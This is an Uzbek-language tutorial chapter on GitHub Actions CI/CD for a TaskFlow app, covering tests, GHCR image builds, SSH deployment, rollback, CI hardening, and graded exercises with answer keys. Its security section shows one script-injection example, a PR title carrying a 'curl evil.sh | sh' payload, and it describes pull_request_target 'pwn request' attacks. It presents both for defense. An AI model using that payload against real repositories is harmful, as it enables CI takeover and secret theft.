---
num: 11
title: CI/CD: GitHub Actions bilan tekshirish, image qurish va deploy
short: CI/CD
en: Continuous integration and delivery with GitHub Actions
zone: amber
zonename: DevOps
roadmap: 30-hafta
time: 8–10 soat
versions: GitHub Actions (2026) · checkout v7 · setup-node v7 · build-push-action v7
lead: Hozir TaskFlow’ni chiqarish uchun kimdir noutbukida testlarni ishga tushirishni (unutmasa), image qurishni, server’ga SSH bilan kirib migratsiya va `docker compose up` ni to‘g‘ri tartibda bajarishni eslashi kerak. Har qo‘lda bajariladigan qadam — xato manbai. **CI** (continuous integration) har o‘zgarishni avtomatik tekshiradi: lint, tiplar, testlar haqiqiy PostgreSQL va Redis bilan, build. **CD** (continuous delivery/deployment) tekshirilgan commit’dan image quradi, registry’ga qo‘yadi va server’ga bir xil, takrorlanadigan usulda chiqaradi. Bob GitHub Actions tushunchalarini, TaskFlow uchun CI workflow’ini, Docker image’larni GHCR’ga qurishni, migratsiya va sog‘liq tekshiruvi bilan deploy’ni, orqaga qaytarishni va — eng muhimi — CI’ning o‘zini xavfsiz qilishni (ta’minot zanjiri, sirlar, `pull_request_target`) beradi. Misol — shu qo‘llanmaning `.github/workflows` papkasi. Mashqlarda workflow YAML’larini yozasiz — testlar ularni tahlil qiladi.
---

## CI/CD nima

::: fig TaskFlow pipeline’i: PR tekshiruvi → image → staging → production
<!--dg:cicd_pipeline-->
:::

**Vazifasi.** Kodni birlashtirish va chiqarishni **avtomatik, takrorlanuvchan va tez** qilish:

| Bosqich | Qachon | Nima | Natija |
|---|---|---|---|
| **CI** | Har push va PR | Lint, typecheck, unit + integratsiya testlari, build, migratsiya tekshiruvi | PR’ga ✓ yoki ✗; ✗ bo‘lsa merge yo‘q |
| **Delivery** | `main` ga merge | Docker image’lar qurilib, commit SHA tag’i bilan registry’ga | Istalgan payt chiqarishga tayyor artefakt |
| **Deployment** | Avtomatik (staging) yoki tasdiq bilan (production) | Migratsiya → yangi konteynerlar → health check | Ishlayotgan yangi versiya yoki avtomatik orqaga qaytish |

**Asosiy qoidalar:** `main` doim chiqarishga yaroqli (**trunk-based** — qisqa branch’lar, kichik PR’lar); bitta commit’dan **bitta image** quriladi va u staging’dan production’ga **o‘zgarmay** o‘tadi (muhitlar farqi — faqat env o‘zgaruvchilari); deploy — bitta tugma yoki avtomatik, qo‘lda SSH emas.

## GitHub Actions tushunchalari

| Tushuncha | Nima |
|---|---|
| **Workflow** | `.github/workflows/*.yml` dagi fayl: qachon (`on`) va nima (`jobs`) |
| **Event** | `push`, `pull_request`, `workflow_dispatch` (qo‘lda), `schedule` (cron), `workflow_run` (boshqa workflow tugagach), `release` |
| **Job** | Alohida runner (VM) da bajariladigan qadamlar to‘plami; job’lar **parallel**, `needs` bilan ketma-ket |
| **Step** | `run:` (shell buyrug‘i) yoki `uses:` (tayyor action) |
| **Runner** | `ubuntu-latest` (GitHub’niki) yoki o‘zingizniki (self-hosted) |
| **Action** | Qayta ishlatiladigan qadam: `actions/checkout`, `actions/setup-node`, `docker/build-push-action` |
| **Secrets / Variables** | Maxfiy (`secrets.X`, logda yashiriladi) va oddiy (`vars.X`) sozlamalar; repo, environment yoki tashkilot darajasida |
| **Environment** | `staging`, `production`: o‘z sirlari, himoya qoidalari (tasdiqlovchilar, kutish, branch cheklovi) |
| **`GITHUB_TOKEN`** | Har ishga tushishda beriladigan vaqtinchalik token; huquqlari `permissions:` bilan |

::: api on: { push, pull_request, workflow_dispatch, schedule } ¦ GitHub Actions
Workflow’ni ishga tushiradigan hodisalar. Filtrlar: `branches`, `tags`, `paths` (faqat shu fayllar o‘zgarsa). `schedule` — cron (2026-martdan `timezone` bilan).

```yaml
on:
  push:
    branches: [main]
  pull_request:                       # fork’dan kelgan PR — sirlarsiz, read-only token
  workflow_dispatch:                  # Actions sahifasida “Run workflow” tugmasi
  schedule:
    - cron: '0 3 * * 1'
      timezone: Asia/Tashkent         # dushanba 03:00 Toshkent vaqti
```

**Tipik xato:** `pull_request_target` ni “fork PR’lariga sirlar kerak” deb ishlatish — u **asosiy repo huquqlari va sirlari** bilan ishlaydi; fork kodini checkout qilib bajarsa — repo egallanadi (“pwn request”). 2026-dekabrdan ochiq repolarda u standart holatda o‘chirilgan.
:::

::: api jobs.<id>: { runs-on, needs, if, services, strategy, timeout-minutes } ¦ GitHub Actions
Job — bitta toza VM. `needs` — bog‘liqlik (va oldingi job natijalari `needs.x.outputs`), `if` — shart, `services` — yon konteynerlar (PostgreSQL, Redis), `strategy.matrix` — bir job’ni bir nechta parametr bilan, `timeout-minutes` — osilib qolgan job (standart 360 daqiqa!) pulni yemasin.

```yaml
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    services:
      postgres:
        image: postgres:18-alpine
        env: { POSTGRES_USER: taskflow, POSTGRES_PASSWORD: taskflow, POSTGRES_DB: taskflow_test }
        ports: ['5432:5432']
        options: >-
          --health-cmd "pg_isready -U taskflow" --health-interval 5s --health-retries 20
    steps: …
  build:
    needs: [test]
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
```
:::

::: api permissions · concurrency ¦ GitHub Actions
`permissions` — `GITHUB_TOKEN` huquqlari: yuqorida **minimal** (`contents: read`), kerakli job’da kengaytiring (`packages: write` — GHCR’ga push, `id-token: write` — OIDC). `concurrency` — bir guruhda bitta ishga tushish: PR’da eski tekshiruvni bekor qilish, deploy’da esa **navbat** (bekor qilmaslik).

```yaml
permissions:
  contents: read

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}   # main’dagi build’lar bekor qilinmaydi
```
:::

## TaskFlow uchun CI

```yaml
name: CI
on:
  push: { branches: [main] }
  pull_request:

permissions:
  contents: read

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  api:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    defaults: { run: { working-directory: api } }
    services:
      postgres:
        image: postgres:18-alpine
        env: { POSTGRES_USER: taskflow, POSTGRES_PASSWORD: taskflow, POSTGRES_DB: taskflow_test }
        ports: ['5432:5432']
        options: --health-cmd "pg_isready -U taskflow" --health-interval 5s --health-retries 20
      redis:
        image: redis:8-alpine
        ports: ['6379:6379']
    env:
      DATABASE_URL: postgresql://taskflow:taskflow@localhost:5432/taskflow_test
      REDIS_URL: redis://localhost:6379
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with: { persist-credentials: false }
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '26'
          cache: npm
          cache-dependency-path: api/package-lock.json
      - run: npm ci
      - run: npm run lint
      - run: npm run typecheck
      - name: Migratsiyalar schema.prisma bilan mos
        run: npx prisma migrate diff --from-migrations prisma/migrations --to-schema prisma/schema.prisma --exit-code
      - run: npx prisma migrate deploy
      - run: npm test -- --coverage
      - run: npm run build
```

- **Integratsiya testlari haqiqiy PostgreSQL va Redis bilan** (`services`) — mock’lar RLS, unikal cheklovlar, tranzaksiyalarni tekshirmaydi (5-bob).
- **Migratsiya “drift” tekshiruvi:** `schema.prisma` o‘zgargan, lekin migratsiya yaratilmagan bo‘lsa — `migrate diff --exit-code` 2 qaytaradi va CI to‘xtaydi (6-bob). Migratsiyalar katalogini solishtirish uchun **shadow baza** kerak: `prisma.config.ts` da `datasource.shadowDatabaseUrl` (CI’da o‘sha PostgreSQL servisidagi ikkinchi baza, masalan `createdb taskflow_shadow`).
- **Kesh:** `setup-node` `cache: npm` — `~/.npm` saqlanadi, `npm ci` tezlashadi. `node_modules` ni keshlamang — `npm ci` uni baribir o‘chiradi.
- **Tezlik:** job’lar parallel (api, web, e2e); Playwright testlarini `--shard=1/4` bilan matrix’ga bo‘lish; `paths` filtri bilan hujjat o‘zgarishida og‘ir job’larni o‘tkazib yuborish.
- **Branch himoyasi** (Settings → Rules): `main` ga faqat PR orqali, CI job’lari **majburiy** (required status checks), kamida bitta review, `.github/workflows/**` uchun CODEOWNERS.

## Image’lar: build va registry

```yaml
  images:
    needs: [api, web, e2e]
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write                 # ghcr.io ga push
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with: { persist-credentials: false }
      - uses: docker/setup-buildx-action@f87e5991a6d7451dcb8d9637bfbc97413f497069 # v4.4.1
      - uses: docker/login-action@8aa5831fb8d48d8f76594c7ddde61ae58019f550 # v4.8.0
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: meta
        uses: docker/metadata-action@dc802804100637a589fabce1cb79ff13a1411302 # v6.2.0
        with:
          images: ghcr.io/${{ github.repository_owner }}/taskflow-api
          tags: type=sha,format=long
      - uses: docker/build-push-action@c3c9e263c25d99ce0380d002d59b67737d91b0dc # v7.4.0
        with:
          context: api
          push: true
          tags: ${{ steps.meta.outputs.tags }}
          labels: ${{ steps.meta.outputs.labels }}
          cache-from: type=gha,scope=api
          cache-to: type=gha,mode=max,scope=api
          provenance: mode=max
          sbom: true
```

- **Tag — commit SHA** (`sha-3f2a…`): deploy aniq qaysi kod ekanini biladi, orqaga qaytish — oldingi SHA. `latest` faqat qulaylik uchun, deploy’da ishlatilmaydi.
- **`cache-from/to: type=gha`** — BuildKit qatlam keshi CI ishga tushishlari orasida (9-bob): `npm ci` qatlami qayta ishlatiladi.
- **Provenance va SBOM** — image qaysi repo, commit va workflow’dan qurilgani hamda ichidagi paketlar ro‘yxati image bilan birga saqlanadi (ta’minot zanjiri).

## Deploy

::: fig Deploy: migratsiya, yangi konteynerlar, health check va orqaga qaytish
<!--dg:deploy_flow-->
:::

Bitta VPS uchun eng sodda ishonchli yo‘l — **SSH + Docker Compose** (shu qo‘llanmaning `deploy.yml` i):

```yaml
name: Deploy
on:
  workflow_run:
    workflows: [CI]
    types: [completed]
    branches: [main]
  workflow_dispatch:
    inputs:
      sha: { description: 'Qaysi commit (orqaga qaytish uchun)', required: false }

permissions:
  contents: read

concurrency:
  group: deploy-production
  cancel-in-progress: false               # deploy’ni yarmida to‘xtatmaslik

jobs:
  deploy:
    if: github.event_name == 'workflow_dispatch' || github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment:
      name: production                    # tasdiqlovchi, faqat main, production sirlari
      url: https://taskflow.uz
    env:
      SHA: ${{ inputs.sha || github.event.workflow_run.head_sha }}
    steps:
      - name: SSH kaliti
        env:
          SSH_KEY: ${{ secrets.DEPLOY_SSH_KEY }}
          KNOWN_HOSTS: ${{ secrets.DEPLOY_KNOWN_HOSTS }}
        run: |
          install -m 700 -d ~/.ssh
          printf '%s\n' "$SSH_KEY" > ~/.ssh/deploy && chmod 600 ~/.ssh/deploy
          printf '%s\n' "$KNOWN_HOSTS" > ~/.ssh/known_hosts
      - name: Migratsiya va yangi versiya
        run: |
          ssh -i ~/.ssh/deploy deploy@${{ vars.DEPLOY_HOST }} "cd /opt/taskflow && \
            export API_IMAGE=ghcr.io/acme/taskflow-api:sha-$SHA && \
            docker compose pull && \
            docker compose run --rm migrate && \
            docker compose up -d --no-build --remove-orphans"
      - name: Health check
        run: |
          for i in $(seq 1 30); do curl -fsS https://taskflow.uz/api/health/ready && exit 0; sleep 2; done
          exit 1
```

**Deploy strategiyalari:**

| Strategiya | Qanday | Uzilish | Qachon |
|---|---|---|---|
| **Recreate** (`compose up -d`) | Eski konteyner to‘xtaydi, yangisi ko‘tariladi | Bir necha soniya | Kichik loyiha, tungi deploy |
| **Rolling** | Nusxalar birma-bir almashtiriladi, har biri sog‘lom bo‘lgach keyingisi | Yo‘q | 2+ nusxa; Kubernetes, `docker rollout`, Kamal |
| **Blue-green** | Yangi versiya yonida to‘liq ko‘tariladi, proxy bir zumda o‘tkaziladi | Yo‘q, bir zumda qaytish | Muhim tizimlar, ikki baravar resurs |
| **Canary** | Trafikning 5% yangi versiyaga, metrikalar yaxshi bo‘lsa — ko‘proq | Yo‘q | Katta trafik, kuchli monitoring (12-bob) |

**Migratsiyalar va uzilishsiz deploy:** yangi va eski kod bir vaqtda ishlashi mumkin (rolling, blue-green) — shuning uchun migratsiyalar **orqaga mos** bo‘lishi kerak: expand → migrate → contract (6-bob). Ustunni o‘chirish — keyingi relizda, eski kod endi ishlatmagandan keyin.

**Orqaga qaytish (rollback):** oldingi SHA bilan `workflow_dispatch` — image’lar registry’da bor, qayta qurish shart emas. Migratsiya orqaga qaytmaydi — shuning uchun migratsiyalar oldinga mos va kichik; ma’lumotni buzadigan o‘zgarish oldidan zaxira nusxa.

**Bulutga deploy:** uzoq muddatli kalitlar o‘rniga **OIDC** — `permissions: id-token: write` va bulut provayderi (AWS, GCP, Azure) GitHub’ning qisqa muddatli tokeniga ishonadi: repoda bulut sirlari umuman saqlanmaydi.

## CI xavfsizligi

CI — eng kuchli huquqlarga ega tizimlardan biri: production sirlari, registry’ga yozish, server’ga SSH. Unga hujum — butun mahsulotga hujum (2025-yilda `tj-actions/changed-files` action’i buzilib, minglab repolarning sirlari loglarga chiqqan).

- **Action’larni commit SHA bilan mahkamlang:** `uses: actions/checkout@3d3c42e…  # v7.0.1`. Tag (`@v7`) ni muallif yoki buzg‘unchi boshqa commit’ga ko‘chirishi mumkin, SHA — yo‘q. Dependabot (`github-actions` ekotizimi) SHA’larni yangilab PR ochadi; `cooldown` — yangi relizdan keyin bir necha kun kutish.
- **Minimal `permissions`**: yuqorida `contents: read`, yozish huquqi faqat kerakli job’da.
- **`persist-credentials: false`** (`actions/checkout`) — token `.git/config` da qolib, keyingi qadamlar (yoki zararlangan paket skripti) ishlatmasin.
- **Skript inyeksiyasi:** `run: echo "${{ github.event.pull_request.title }}"` — PR sarlavhasi `"; curl evil.sh | sh; "` bo‘lsa, buyruq bajariladi. Foydalanuvchi matnini **env orqali** bering: `env: { TITLE: ${{ github.event.pull_request.title }} }` va `run: echo "$TITLE"`.
- **`pull_request_target` va `workflow_run`** — sirlar bilan ishlaydi; fork kodini hech qachon checkout qilib bajarmang. `actions/checkout@v7` bunday holatda fork kodini standart rad etadi; 2026-sentabrdan **workflow execution protections** — kim va qaysi hodisa workflow’ni ishga tushira olishini siyosat bilan cheklash.
- **Sirlar:** environment darajasida (production sirlari faqat production job’ida); logga chiqarmang (`set -x` bilan ehtiyot); `secrets` fork PR’lariga berilmaydi — bu xususiyat, xato emas.
- **Linterlar:** `actionlint` (sintaksis, ifodalar), `zizmor` (xavfsizlik: inyeksiya, mahkamlanmagan action’lar, ortiqcha huquqlar).

::: rare
- **Reusable workflow’lar** (`on: workflow_call`) va **composite action**’lar — bir xil CI’ni ko‘p repoda.
- **Merge queue** — PR’lar `main` ga navbat bilan, har biri oxirgi `main` bilan birga tekshirilib qo‘shiladi.
- **Parallel qadamlar** (2026-iyun) — `parallel:` guruhi yoki `background: true` + `wait`/`cancel` (masalan, server’ni fonda ko‘tarib, e2e testlarni yurgizish).
- **Self-hosted va kattaroq runner’lar**, ARM64 runner’lar.
- **`act`** — workflow’ni lokal Docker’da sinash.
- **release-please / semantic-release** — conventional commit’lardan versiya va CHANGELOG.
- **GitOps** (Argo CD, Flux) — Kubernetes’da kerakli holat Git’da, klaster o‘zi moslashadi.
- **Artifact attestations** (`actions/attest-build-provenance`) — image’ga imzolangan kelib chiqish guvohnomasi, deploy oldidan `gh attestation verify`.
:::

## Muqobillar

| Vosita | Qachon |
|---|---|
| **GitLab CI/CD** | GitLab’da kod; kuchli o‘rnatilgan registry, environment’lar |
| **Forgejo / Gitea Actions, Woodpecker** | O‘z serveringizda Git + CI, GitHub Actions sintaksisiga yaqin |
| **CircleCI, Buildkite** | Katta monorepo’lar, nozik parallellik, o‘z agentlari |
| **Jenkins** | Eski korporativ muhit, plaginlar |
| **Dagger** | Pipeline’ni kod (TS/Go/Python) sifatida, lokal va CI’da bir xil |
| **Kamal** | SSH orqali Docker’ni uzilishsiz deploy qilish vositasi (proxy + rolling) |
| **Coolify, Dokku** | O‘z serveringizda PaaS: `git push` → deploy |
| **Argo CD / Flux** | Kubernetes uchun GitOps |

## Tipik xatolar

1. **Testlar faqat lokal** — CI yo‘q yoki majburiy emas (branch himoyasisiz).
2. **Har muhit uchun alohida build** — staging’da sinalgan image production’ga bormaydi.
3. **`latest` tag bilan deploy** — nima chiqqani noma’lum, orqaga qaytish yo‘q.
4. **Migratsiya deploy’dan tashqarida** yoki orqaga mos emas — eski nusxalar yiqiladi.
5. **Health check’siz deploy** — “muvaffaqiyatli” deploy, ishlamaydigan sayt.
6. **Action’lar `@main`/`@v7` da** — ta’minot zanjiri hujumi.
7. **`permissions` berilmagan** (keng standart huquqlar) yoki `write-all`.
8. **`${{ github.event.* }}` to‘g‘ridan-to‘g‘ri `run:` ichida** — inyeksiya.
9. **`timeout-minutes` yo‘q** — osilgan job 6 soat daqiqa yeydi.
10. **Deploy’da `cancel-in-progress: true`** — yarim deploy, buzilgan holat.

## Xavfsizlik

- **Eng kam huquq:** `permissions` har workflow’da, environment’larda tasdiqlovchilar va branch cheklovi; deploy kaliti server’da faqat `deploy` foydalanuvchisi (docker guruhi) uchun.
- **Mahkamlangan bog‘liqliklar:** action’lar SHA bilan, `npm ci` lock fayl bilan, Dependabot `cooldown`.
- **Sirlar** faqat kerakli job/environment’da; OIDC bilan uzoq muddatli bulut kalitlarisiz; sizib chiqqan sirni darhol aylantiring (rotate).
- **Ishonchsiz kirish** (PR sarlavhasi, branch nomi, issue matni) — faqat env orqali, hech qachon `${{ }}` bilan `run:` ga emas.
- **Fork PR’lari** sirlarsiz `pull_request` da; `pull_request_target`/`workflow_run` da fork kodi bajarilmaydi.
- **Artefaktlar va loglarda sir yo‘q**; image’da `.env` yo‘q (9-bob).
- **`.github/workflows/**`** o‘zgarishlari CODEOWNERS review’siz merge qilinmaydi.

::: new GitHub Actions 2025–2026
- **Narxlar** (2026-yanvar): GitHub runner’lari 39% gacha arzonlashdi; self-hosted runner uchun daqiqalik to‘lov rejasi keyinga qoldirildi; ochiq repolarda Actions bepul.
- **YAML anchor’lar** (2025-sentabr) — `&` va `*` qo‘llab-quvvatlanadi, merge kalitlari (`<<`) — yo‘q.
- **`case()` funksiyasi** (2026-yanvar): `${{ case(github.ref == 'refs/heads/main', 'production', 'staging') }}`.
- **`schedule` da `timezone`** va **`environment` da `deployment: false`** (2026-mart) — muhit sirlari deployment yozuvisiz.
- **Parallel qadamlar** (2026-iyun): `parallel:`, `background: true`, `wait`, `wait-all`, `cancel` (job’da bir vaqtda 10 tagacha).
- **Workflow execution protections** (2026-sentabr, GA): actor va hodisa qoidalari; ochiq repolarda `pull_request_target` standart o‘chirilgan, 2026-yil 2-dekabrdan majburiy.
- **`ubuntu-latest` → Ubuntu 26.04** (2026-oktabr–noyabr): Node 24, Docker 29, Compose 5, `sudo-rs`, Rust coreutils, `/tmp` — tmpfs.
- **Action’lar:** `checkout@v7` (fork PR’larini `pull_request_target` da rad etadi), `setup-node@v7` (soxta `NODE_AUTH_TOKEN` yo‘q), `setup-python@v7`, Docker action’lari `setup-buildx@v4`, `login@v4`, `metadata@v6`, `build-push@v7` — hammasi node24 runtime’ida (runner ≥ 2.327.1).
:::

## Mashqlar

Mashqlarda **workflow YAML**’ini yozasiz. Sandbox uni tahlil qiladi (`config.on`, `config.jobs.<id>.steps` …), testlar esa qoidalarni tekshiradi: trigger’lar, huquqlar, qadamlar tartibi, servislar, xavfsizlik. Action versiyalari uchun shu bobdagi SHA’lardan foydalaning (testlar ba’zan faqat action nomini, ba’zan mahkamlanganini tekshiradi).

:::: ex oson | Birinchi CI
`ci.yml`: `main` ga push va har PR’da; `permissions: contents: read`; `test` job’i `ubuntu-latest` da, `timeout-minutes: 10`: checkout, `setup-node` (Node `26`, `cache: npm`), `npm ci`, `npm run lint`, `npm test`.
::: ans
```yaml
name: CI
on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '26'
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npm test
```
:::
::::

:::: ex o‘rta | Haqiqiy baza bilan testlar
`test` job’iga `services`: `postgres` (`postgres:18-alpine`, foydalanuvchi/parol/baza `taskflow`/`taskflow`/`taskflow_test`, `5432:5432`, `pg_isready` health options) va `redis` (`redis:8-alpine`, `6379:6379`); job `env` da `DATABASE_URL` (`localhost:5432/taskflow_test`) va `REDIS_URL`; `npm ci` dan keyin `npx prisma migrate deploy`, keyin `npm test`. PR’larda eski tekshiruv bekor qilinsin (`concurrency`), `main` da — yo‘q.
::: ans
```yaml
name: CI
on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    services:
      postgres:
        image: postgres:18-alpine
        env:
          POSTGRES_USER: taskflow
          POSTGRES_PASSWORD: taskflow
          POSTGRES_DB: taskflow_test
        ports: ['5432:5432']
        options: >-
          --health-cmd "pg_isready -U taskflow -d taskflow_test"
          --health-interval 5s --health-retries 20
      redis:
        image: redis:8-alpine
        ports: ['6379:6379']
    env:
      DATABASE_URL: postgresql://taskflow:taskflow@localhost:5432/taskflow_test
      REDIS_URL: redis://localhost:6379
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '26'
          cache: npm
      - run: npm ci
      - run: npx prisma migrate deploy
      - run: npm test
```
:::
::::

:::: ex o‘rta | Image’ni GHCR’ga
`image` job’i: faqat `test` muvaffaqiyatli bo‘lgach va faqat `main` ga push’da; `permissions` — `contents: read`, `packages: write`; qadamlar: checkout, `docker/setup-buildx-action`, `docker/login-action` (`ghcr.io`, `github.actor`, `secrets.GITHUB_TOKEN`), `docker/metadata-action` (`ghcr.io/<owner>/taskflow-api`, tag `type=sha,format=long`), `docker/build-push-action` (`push: true`, meta tag va label’lari, `type=gha` kesh).
::: ans
```yaml
  image:
    needs: [test]
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    timeout-minutes: 20
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: docker/setup-buildx-action@f87e5991a6d7451dcb8d9637bfbc97413f497069 # v4.4.1
      - uses: docker/login-action@8aa5831fb8d48d8f76594c7ddde61ae58019f550 # v4.8.0
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: meta
        uses: docker/metadata-action@dc802804100637a589fabce1cb79ff13a1411302 # v6.2.0
        with:
          images: ghcr.io/${{ github.repository_owner }}/taskflow-api
          tags: type=sha,format=long
      - uses: docker/build-push-action@c3c9e263c25d99ce0380d002d59b67737d91b0dc # v7.4.0
        with:
          push: true
          tags: ${{ steps.meta.outputs.tags }}
          labels: ${{ steps.meta.outputs.labels }}
          cache-from: type=gha
          cache-to: type=gha,mode=max
```
(To‘liq faylda `on`, `permissions` va `test` job’i ham bo‘ladi.)
:::
::::

:::: ex qiyin | Xavfli workflow
Starter’dagi “PR’ga avtomatik izoh” workflow’i to‘rt xil xavfli: `pull_request_target` + PR kodini checkout qilib `npm install` bajaradi, `permissions: write-all`, action’lar `@main`/`@v7` da, `run:` ichida `${{ github.event.pull_request.title }}`. Tuzating: `pull_request` hodisasi; yuqorida `contents: read`, job’da faqat `pull-requests: write`; barcha `uses` — 40 belgili SHA; sarlavha `env` orqali; checkout’da `persist-credentials: false`; `run:` ichida `secrets.` va `github.event.` qolmasin.
::: ans
```yaml
name: PR izohi
on:
  pull_request:

permissions:
  contents: read

jobs:
  comment:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    permissions:
      contents: read
      pull-requests: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Sarlavhani tekshirish
        env:
          TITLE: ${{ github.event.pull_request.title }}
        run: |
          case "$TITLE" in
            feat:*|fix:*|docs:*|chore:*) echo "Sarlavha conventional commit formatida" ;;
            *) echo "::warning::Sarlavha 'feat: …' yoki 'fix: …' bilan boshlansin" ;;
          esac
      - name: Izoh
        env:
          GH_TOKEN: ${{ github.token }}
          PR: ${{ github.event.pull_request.number }}
        run: gh pr comment "$PR" --body "Rahmat! CI tekshiruvi boshlandi."
```
:::
::::

:::: ex qiyin | Production deploy
`deploy.yml`: `CI` workflow’i `main` da tugagach (`workflow_run`, `completed`) va qo‘lda (`workflow_dispatch`, ixtiyoriy `sha` kiritmasi bilan); `concurrency` — `deploy-production`, **bekor qilinmaydi**; job `if` — qo‘lda yoki CI `success`; `environment: production` (`url` bilan); `timeout-minutes`; qadamlar: SSH kaliti (sirlar `env` orqali), keyin bitta `run` da tartib bilan `docker compose pull` → `docker compose run --rm migrate` → `docker compose up -d`, image tag’i — `SHA` (`latest` emas); oxirida `curl` bilan health check.
::: ans
```yaml
name: Deploy
on:
  workflow_run:
    workflows: [CI]
    types: [completed]
    branches: [main]
  workflow_dispatch:
    inputs:
      sha:
        description: Qaysi commit
        required: false

permissions:
  contents: read

concurrency:
  group: deploy-production
  cancel-in-progress: false

jobs:
  deploy:
    if: github.event_name == 'workflow_dispatch' || github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment:
      name: production
      url: https://taskflow.uz
    env:
      SHA: ${{ inputs.sha || github.event.workflow_run.head_sha }}
    steps:
      - name: SSH kaliti
        env:
          SSH_KEY: ${{ secrets.DEPLOY_SSH_KEY }}
          KNOWN_HOSTS: ${{ secrets.DEPLOY_KNOWN_HOSTS }}
        run: |
          install -m 700 -d ~/.ssh
          printf '%s\n' "$SSH_KEY" > ~/.ssh/deploy && chmod 600 ~/.ssh/deploy
          printf '%s\n' "$KNOWN_HOSTS" > ~/.ssh/known_hosts
      - name: Migratsiya va yangi versiya
        run: |
          ssh -i ~/.ssh/deploy deploy@taskflow.uz "cd /opt/taskflow && \
            export API_IMAGE=ghcr.io/acme/taskflow-api:sha-$SHA && \
            docker compose pull && \
            docker compose run --rm migrate && \
            docker compose up -d --no-build"
      - name: Health check
        run: |
          for i in $(seq 1 30); do
            curl -fsS https://taskflow.uz/api/health/ready && exit 0
            sleep 2
          done
          exit 1
```
:::
::::

:::: ex o‘rta | Yomon migratsiya va orqaga qaytish
Deploy’dan keyin API `column "due_at" does not exist` bilan yiqilmoqda: yangi kod `tasks.due_date` ni `due_at` ga qayta nomlovchi migratsiya bilan chiqdi, rolling deploy paytida eski nusxalar ham ishlayapti. Hozir nima qilasiz va bu qayta takrorlanmasligi uchun pipeline’ga nimani qo‘shasiz?
::: ans
**Hozir:** oldingi SHA bilan qo‘lda deploy (`workflow_dispatch`, `sha`) — lekin baza allaqachon yangi sxemada: eski kod `due_date` ni topa olmaydi. Shuning uchun tezkor yechim — oldinga tuzatish (hotfix) yoki ustunni qaytaruvchi migratsiya (`ALTER TABLE … RENAME COLUMN due_at TO due_date` — faqat yangi kod ham to‘xtatilgan bo‘lsa). Zaxiradan tiklash — oxirgi chora (deploy’dan keyingi ma’lumot yo‘qoladi). **Oldini olish:** qayta nomlash o‘rniga expand–contract (6-bob): 1) `due_at` qo‘shish va ikkalasiga yozish, ma’lumotni ko‘chirish; 2) kodni `due_at` ga o‘tkazish; 3) keyingi relizda `due_date` ni o‘chirish. Pipeline’da: CI’da migratsiyalarni **oldingi reliz kodi** bilan ham sinash (yoki `RENAME`/`DROP COLUMN` ni linter bilan taqiqlash — masalan, Squawk), staging’da avtomatik deploy + smoke test, production — tasdiq bilan, deploy’dan keyin xatolar ulushi bo‘yicha avtomatik alert (12-bob).
:::
::::

::: q
1. CI, continuous delivery va continuous deployment farqi.
2. Workflow, job, step, runner, action — har biri nima?
3. Nega integratsiya testlari `services` dagi haqiqiy PostgreSQL bilan?
4. Image tag’i sifatida nega commit SHA va nega bitta image barcha muhitlarga?
5. `concurrency` ning CI va deploy’dagi farqli sozlanishi.
6. Deploy strategiyalari: recreate, rolling, blue-green, canary.
7. Uzilishsiz deploy uchun migratsiyalarga qanday talab?
8. Action’larni SHA bilan mahkamlash va `permissions` nima uchun?
9. Skript inyeksiyasi va `pull_request_target` xavfi.
:::

::: src
- [GitHub Actions documentation](https://docs.github.com/actions)
- [Workflow syntax](https://docs.github.com/actions/reference/workflows-and-actions/workflow-syntax)
- [Security hardening for GitHub Actions](https://docs.github.com/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)
- [Docker: GitHub Actions cache](https://docs.docker.com/build/ci/github-actions/cache/)
- [Workflow execution protections GA](https://github.blog/changelog/2026-09-17-workflow-execution-protections-in-github-actions-generally-available/)
- [Actions steps can now be run in parallel](https://github.blog/changelog/2026-06-25-actions-steps-can-now-be-run-in-parallel/)
- [2026 pricing changes for GitHub Actions](https://github.com/resources/insights/2026-pricing-changes-for-github-actions)
- [actions/checkout](https://github.com/actions/checkout)
- [zizmor](https://docs.zizmor.sh/) · [actionlint](https://github.com/rhysd/actionlint)
:::
